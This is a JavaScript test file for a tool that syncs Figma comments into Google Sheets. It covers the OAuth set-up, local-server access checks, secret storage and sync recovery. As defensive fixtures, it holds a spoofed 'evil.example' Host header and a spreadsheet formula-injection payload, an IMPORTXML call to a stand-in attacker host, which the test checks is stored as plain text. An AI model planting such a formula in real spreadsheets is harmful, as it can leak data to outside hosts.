/**
 * The automatic route: set-up page -> Google sign-in -> Figma token -> sheet created -> syncing.
 * Google and Figma are simulated (sample/fake-world.js); the app server and the bot are the real code.
 */
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const google = require('../cli/google.js');
const dt = require('../cli/designtrace.js');
const scenario = require('../sample/scenario.js');

const { CLIENT, LINK, fakeWorld, freshConfig, browser } = require('../sample/fake-world.js');

async function fullSetup(w, cfg) {
  const setup = await dt.startSetup(cfg, { fetchImpl: w.fetch });
  const b = browser(setup.url);
  await b.post('/api/client', { json: JSON.stringify(CLIENT) });
  const go = await b.get('/google-start');
  const ask = new URL(go.headers.get('location'));
  w.codes['code-1'] = { challenge: ask.searchParams.get('code_challenge'), redirect: ask.searchParams.get('redirect_uri') };
  const back = await fetch(ask.searchParams.get('redirect_uri') + '/?code=code-1&state=' + ask.searchParams.get('state'), { redirect: 'manual' });
  await b.post('/api/token', { token: 'figd_good' });
  const added = await b.post('/api/add', { link: LINK });
  return { setup, b, ask, back, added };
}

test('set-up page: four steps, then the sheet exists and is filled', async () => {
  const w = fakeWorld(), cfg = freshConfig();
  const setup = await dt.startSetup(cfg, { fetchImpl: w.fetch });
  const b = browser(setup.url);
  assert.match(await (await b.get('/')).text(), /Connect Google: your own client/);
  assert.deepEqual(await b.state().then((s) => [s.client, s.google, s.figma, s.files.length]), [false, false, false, 0]);

  assert.match((await b.post('/api/client', { json: 'not json' })).error, /whole JSON file/);
  assert.match((await b.post('/api/client', { json: '{"foo":1}' })).error, /not a Google OAuth client file/);
  await b.post('/api/client', { json: JSON.stringify(CLIENT) });
  assert.equal((await b.state()).client, true);

  const go = await b.get('/google-start');
  const ask = new URL(go.headers.get('location'));
  assert.equal(ask.origin + ask.pathname, 'https://accounts.example/auth');
  assert.equal(ask.searchParams.get('scope'), 'https://www.googleapis.com/auth/drive.file', 'only sheets the bot creates');
  assert.equal(ask.searchParams.get('code_challenge_method'), 'S256');
  assert.equal(ask.searchParams.get('redirect_uri'), b.base.origin);
  w.codes['code-1'] = { challenge: ask.searchParams.get('code_challenge'), redirect: ask.searchParams.get('redirect_uri') };

  const forged = await fetch(b.base.origin + '/?code=code-1&state=wrong', { redirect: 'manual' });
  assert.equal(forged.status, 400, 'a sign-in answer with the wrong state is refused');
  assert.equal((await b.state()).google, false);
  const go2 = await b.get('/google-start');
  const ask2 = new URL(go2.headers.get('location'));
  w.codes['code-2'] = { challenge: ask2.searchParams.get('code_challenge'), redirect: ask2.searchParams.get('redirect_uri') };
  const back = await fetch(b.base.origin + '/?code=code-2&state=' + ask2.searchParams.get('state'), { redirect: 'manual' });
  assert.equal(back.status, 302);
  assert.equal((await b.state()).google, true);

  assert.match((await b.post('/api/token', { token: '' })).error, /Paste the token/);
  await b.post('/api/token', { token: 'figd_good' });
  assert.equal((await b.state()).figma, true);

  assert.match((await b.post('/api/add', { link: 'https://www.figma.com/board/abc/Jam' })).error, /Only Figma Design/);
  const added = await b.post('/api/add', { link: LINK });
  assert.equal(added.summary, '4 new comments');
  assert.equal(added.name, 'Checkout redesign');
  assert.match((await b.post('/api/add', { link: LINK })).error, /already connected/);

  const id = cfg.settings.files[0].sheetId;
  assert.equal(w.books[id].title, 'DesignTrace - Checkout redesign');
  assert.deepEqual(Object.keys(w.books[id].tabs), ['Start here', 'Inbox', 'Functions', 'Versions', 'Timeline', 'Log', 'Raw']);
  assert.equal(w.cell(id, 'Inbox', 1, 6), 'Function');
  assert.deepEqual([w.cell(id, 'Inbox', 1, 19), w.cell(id, 'Inbox', 1, 20)], ['Area', 'Action']);
  assert.deepEqual(w.formats.filter((x) => /^setBasicFilter/.test(x)), ['setBasicFilter:101', 'setBasicFilter:104'], 'filter buttons on Inbox and Timeline');
  const lists = w.requests.filter((r) => r.setDataValidation).map((r) => r.setDataValidation.range);
  assert.deepEqual(lists.map((r) => [r.sheetId, r.startColumnIndex, r.startRowIndex, r.endRowIndex]), [[101, 5, 1, 5], [101, 18, 1, 5], [101, 19, 1, 5]], 'lists for Function, Area and Action, only on the four rows that hold a comment');
  assert.equal(w.formats.filter((x) => x === 'addProtectedRange').length, 2, 'an are-you-sure warning on Raw and Log');
  assert.equal(w.body(id, 'Inbox').length, 4);
  assert.equal(w.cell(id, 'Inbox', 2, 14), 'Card form');

  await b.post('/api/done', {});
  await setup.done;
  await setup.close();
});

test('set-up page: only this computer, only with the key', async () => {
  const w = fakeWorld(), cfg = freshConfig();
  const setup = await dt.startSetup(cfg, { fetchImpl: w.fetch });
  const b = browser(setup.url);
  assert.equal((await fetch(b.base.origin + '/api/state')).status, 403);
  assert.equal((await fetch(b.base.origin + '/api/state?k=guess')).status, 403);
  assert.equal((await fetch(b.base.origin + '/?k=guess')).status, 403);
  const viaOtherName = await new Promise((resolve) => {
    require('http').get({ host: '127.0.0.1', port: b.base.port, path: '/api/state?k=' + b.key, headers: { Host: 'evil.example' } }, (r) => resolve(r.statusCode));
  });
  assert.equal(viaOtherName, 403, 'a web page on another address cannot reach it');
  const form = await b.get('/api/token', { method: 'POST', headers: { 'Content-Type': 'text/plain' }, body: '{"token":"x"}' });
  assert.equal(form.status, 415, 'a plain web form cannot post to it');
  await setup.close();
});

test('secrets: saved for the owner only, never in the sheet or the settings file', async () => {
  const w = fakeWorld(), cfg = freshConfig();
  const { setup } = await fullSetup(w, cfg);
  const settings = fs.readFileSync(cfg.file('config.json'), 'utf8');
  assert.ok(!/figd_good|refresh-1|client-secret/.test(settings));
  assert.ok(!/figd_good|refresh-1|client-secret/.test(JSON.stringify(w.books)));
  assert.equal(cfg.credentials.figmaToken, 'figd_good');
  if (process.platform !== 'win32') assert.equal(fs.statSync(cfg.file('credentials.json')).mode & 0o077, 0, 'no access for other users');
  await setup.close();
});

test('the 5pm check through Google Sheets: edits in the sheet and changes in Figma merge', async () => {
  const w = fakeWorld(), cfg = freshConfig();
  const { setup } = await fullSetup(w, cfg);
  await setup.close();
  const id = cfg.settings.files[0].sheetId;
  const ctx = () => ({ fetchImpl: w.fetch, now: scenario.syncs[1].now });

  /* the designer types in the sheet */
  w.type(id, 'Inbox', w.rowOf(id, 'Inbox', '1001'), 6, 'Checkout / Payment / Card form');
  w.type(id, 'Inbox', w.rowOf(id, 'Inbox', '1001'), 7, 'v1');
  w.figma = scenario.syncs[1].figma;
  let [r] = await dt.syncAll(cfg, ctx());
  assert.equal(r.summary, '1 new comment, 3 new replies, 2 resolved, 1 edited');
  const amy = w.rowOf(id, 'Inbox', '1001');
  assert.equal(w.cell(id, 'Inbox', amy, 6), 'Checkout / Payment / Card form', 'typed cells are untouched');
  assert.equal(w.cell(id, 'Inbox', amy, 10), 'Resolved 2026-03-04 16:35');
  assert.equal(w.cell(id, 'Inbox', amy, 13), 'Amy, Ben');
  assert.equal(w.body(id, 'Inbox').length, 5);
  assert.equal(w.cell(id, 'Inbox', w.rowOf(id, 'Inbox', '1008'), 6), 'Checkout / Payment / Card form', 'pre-filled from the frame');
  assert.deepEqual(w.body(id, 'Functions').map((x) => x[0]), ['Checkout', 'Checkout / Payment', 'Checkout / Payment / Card form']);

  /* led to v2, then a real date typed into the Versions tab (Sheets stores it as a day number) */
  w.type(id, 'Inbox', amy, 8, 'v2');
  await dt.syncAll(cfg, ctx());
  const v2 = w.rowOf(id, 'Versions', 'Checkout / Payment / Card form') + 1;
  assert.equal(w.cell(id, 'Versions', v2, 2), 'v2');
  w.type(id, 'Versions', v2, 3, 46085.69444444445);
  w.type(id, 'Versions', v2, 4, 'CVV moved beside expiry');
  await dt.syncAll(cfg, ctx());
  const line = w.body(id, 'Timeline').find((x) => x[3] === 'Version' && x[1] === 'v2');
  assert.equal(line[2], '2026-03-04 16:40');
  assert.match(line[5], /CVV moved beside expiry/);
  assert.match(line[5], /because of Amy/);

  /* a quiet heartbeat: reads only, no writes */
  w.calls.length = 0;
  [r] = await dt.syncAll(cfg, ctx());
  assert.equal(r.writes, 0);
  assert.ok(!w.calls.some((c) => /^POST sheets/.test(c)), 'nothing written to Google: ' + w.calls.join(', '));
  assert.equal(w.calls.filter((c) => /sheets\.googleapis/.test(c)).length, 2, 'two Google reads per quiet heartbeat');
});

test('trouble with Figma or Google never damages the sheet, and it catches up', async () => {
  const w = fakeWorld(), cfg = freshConfig();
  const { setup } = await fullSetup(w, cfg);
  await setup.close();
  const id = cfg.settings.files[0].sheetId;
  const before = JSON.stringify(w.books[id].tabs.Raw.cells);
  w.figma = scenario.syncs[1].figma;

  for (const code of [401, 429, 500]) {
    w.figmaFail = code;
    const [r] = await dt.syncAll(cfg, { fetchImpl: w.fetch });
    assert.ok(r.problem, 'Figma ' + code + ' is reported');
    assert.equal(JSON.stringify(w.books[id].tabs.Raw.cells), before);
  }
  w.figmaFail = 0;
  for (const code of [403, 404, 429, 500]) {
    w.googleFail = code;
    const [r] = await dt.syncAll(cfg, { fetchImpl: w.fetch });
    assert.match(r.problem, /Google/);
  }
  w.googleFail = 0;
  w.tokenFail = 'invalid_grant';
  await assert.rejects(dt.syncAll(cfg, { fetchImpl: w.fetch }).then((x) => { if (x[0].problem) throw new Error(x[0].problem); }), /sign-in has expired/);
  w.tokenFail = null;
  assert.equal(JSON.stringify(w.books[id].tabs.Raw.cells), before);

  const [ok] = await dt.syncAll(cfg, { fetchImpl: w.fetch, now: scenario.syncs[1].now });
  assert.equal(ok.problem, '');
  assert.equal(w.body(id, 'Inbox').length, 5);
});

test('a big first import grows the sheet instead of failing, and a deleted tab comes back', async () => {
  const w = fakeWorld(), cfg = freshConfig();
  const comments = [];
  for (let i = 0; i < 2600; i++) {
    comments.push({ id: String(5000 + i), parent_id: '', user: { handle: 'Amy' }, created_at: new Date(Date.UTC(2026, 2, 4, 10, 0, i)).toISOString(),
      resolved_at: null, message: i === 7 ? '=IMPORTXML("http://evil.example","//a")' : 'Comment ' + i, client_meta: null, reactions: [] });
  }
  w.figma = { comments, versions: [], frames: {} };
  const { setup, added } = await fullSetup(w, cfg);
  await setup.close();
  assert.equal(added.summary, '2600 new comments');
  const id = cfg.settings.files[0].sheetId;
  assert.equal(w.body(id, 'Inbox').length, 2600);
  assert.ok(w.books[id].tabs.Inbox.rowCount >= 2601);
  assert.equal(w.cell(id, 'Inbox', w.rowOf(id, 'Inbox', '5007'), 5), '=IMPORTXML("http://evil.example","//a")', 'kept as text');

  delete w.books[id].tabs.Timeline;
  const [r] = await dt.syncAll(cfg, { fetchImpl: w.fetch });
  assert.equal(r.problem, '');
  assert.equal(w.cell(id, 'Timeline', 1, 1), 'Function', 'the missing tab was put back with its header');
});

test('helpers: sheet dates and file names', () => {
  assert.equal(google.serialToLocal(46085), '2026-03-04 00:00');
  assert.equal(google.serialToLocal(46085.69444444445), '2026-03-04 16:40');
  assert.equal(dt.nameFromLink('https://www.figma.com/design/KEY123/My-File%20v2?x=1', 'KEY123'), 'My File v2');
  assert.equal(dt.nameFromLink('https://www.figma.com/design/KEY123/branch/BR1/Feature-A', 'BR1'), 'Feature A');
  assert.equal(dt.nameFromLink('KEY123456789', 'KEY123456789'), 'Figma file KEY123');
});
